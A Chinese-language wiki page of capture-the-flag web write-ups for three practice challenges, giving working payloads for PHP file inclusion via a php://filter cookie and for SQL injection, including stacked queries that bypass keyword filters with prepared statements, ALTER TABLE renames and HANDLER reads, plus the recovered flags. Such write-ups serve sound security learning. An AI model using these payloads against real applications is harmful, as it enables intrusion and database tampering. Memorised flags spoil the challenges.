# Welcome to the ctf-practice wiki!

## WEB目录（TBC）

收集了ctf刷题过程中web的解题思路

***

### Fileinclude

https://adworld.xctf.org.cn/challenges/details?hash=4c0925be-17ac-11ed-9827-fa163e4fa633&task_category_id=3
 
查看源代码：
 
![image](https://user-images.githubusercontent.com/24793807/196469087-c8c4cd7e-e1e5-4920-9d01-4d66bda24dbe.png)

从cookie中读取language，if条件中，若$lan不存在则包含english.php，存在则将$lan拼接.php进行包含

`**Payload: php://filter/read=convert.base64-encode/resource=flag**`

_// php://协议的filter读取源码，read=指定base64转换过滤器，flag进行base64编码_

设置cookie: language=php://filter/read=convert.base64-encode/resource=flag

得到base64加密的flag如下
PD9waHANCiRmbGFnPSJjeWJlcnBlYWNlezVlNTZlYjQzOWU5ZGUzNTVkMTA4ZmNkNDg2YjIwNTk0fSI7DQo/Pg==

解码得flag=cyberpeace{5e56eb439e9de355d108fcd486b20594}

***

### Inget

https://adworld.xctf.org.cn/challenges/details?hash=c178eac4-1625-11ed-abf3-fa163e4fa609
 
基于web页面GET请求注入，SQL注入

Payload: /?id=1’or 1=1--+
 
得到flag：cyberpeace{4ebf9614af1fc576d131491838540aa1}

***

### Supersqli

https://adworld.xctf.org.cn/challenges/details?hash=279780af-0dcb-4a1c-b8d3-fd0410115df9_2&task_category_id=3
 
尝试SQL注入，发现为单引号报错字符型注入
 
当payload为’order by 3#时，报错，说明数据库一共两列
![image](https://user-images.githubusercontent.com/24793807/196471963-6521c149-e6e3-476d-97f7-eb78c5615759.png)
 
尝试输出第一、第二列，发现select等关键词被过滤（包括大小写）

![image](https://user-images.githubusercontent.com/24793807/196472126-d3354330-e477-4a09-aa73-40ff0d995a8a.png)

尝试打印数据库表，payload为`’;show tables#`
 
![image](https://user-images.githubusercontent.com/24793807/196472175-2b87ee67-df04-41b4-9be9-8715c720ee45.png)

发现数据库中有两个表：1919810931114514 和 word

查看表内字段，payload为’;show columns from \`1919810931114514\`#

_// 以纯数字命名的表，操作时要用反引号_
 
发现flag字段

**方法一：预编译**

_/** 预编译：一次编译，多次运行，省去解析优化的过程，防止SQL注入_
_预编译语句：将反复执行的语句的值用占位符替代（模板化/参数化） **/_

EXECUTE [stmt_name] [USING @var_name [, @var_name]…]		//预编译语法

因为select被过滤，所以可以采用预编译的方式进行绕过

1. 编译

set @sql = concat(‘sele’, ‘ct * from \`1919810931114514\`;’);

prepare stmt from @sql;

2. 执行

Execute stmt;#

最终payload如下：

’;set @sql = CONCAT(‘sele’, ‘ct * from \`1919810931114514\`;’); prepare aaa from @sql; EXECUTE aaa;#

发现set和prepare也被过滤，采用大小写绕过，payload为：

’;sEt @sql = CONCAT(‘sele’, ‘ct * from \`1919810931114514\`;’); prepArE aaa from @sql; EXECUTE aaa;#

得到flag：flag{c168d583ed0d4d7196967b28cbd0b5e9}

**方法二：重命名默认数据库**

分析数据库表发现，words表中有两个字段（id和data）, 1919810931114514表中只有一个字段，且已知存的是flag

可以确认默认查询的表为words，使用rename和alter将1919810931114514表改为默认

1. 将words改名为word123

‘;alter table words rename to words123;#

2. 将1919810931114514改名为words

‘;alter table \`1919810931114514\` rename to words;#

3. 现在words表中没有id字段，把flag字段改名为id

‘;alter table words change flag id varchar(100);#

最终payload如下：

‘;alter table words rename to words123;alter table \`1919810931114514`\ rename to words;alter table 
words change flag id varchar(100);#

使用`1’or 1=1#`即可得到flag值

**方法三：handler**

_/** MySQL可以使用select查询数据，也可以使用handler语句_
_该语句是一行一行浏览一个表中的数据 **/_

使用方法如下：

`handler [table_name] open	//打开一张表`

`handler [table_name] read first	//读取第一行内容`

`handler [table_name] read next	//依次获取其他行，最后一行执行完后再执行返回空`

由此构造payload如下：

‘;handler \`1919810931114514\` open; handler \`1919810931114514\` read first;#

得到flag：flag{c168d583ed0d4d7196967b28cbd0b5e9}

***


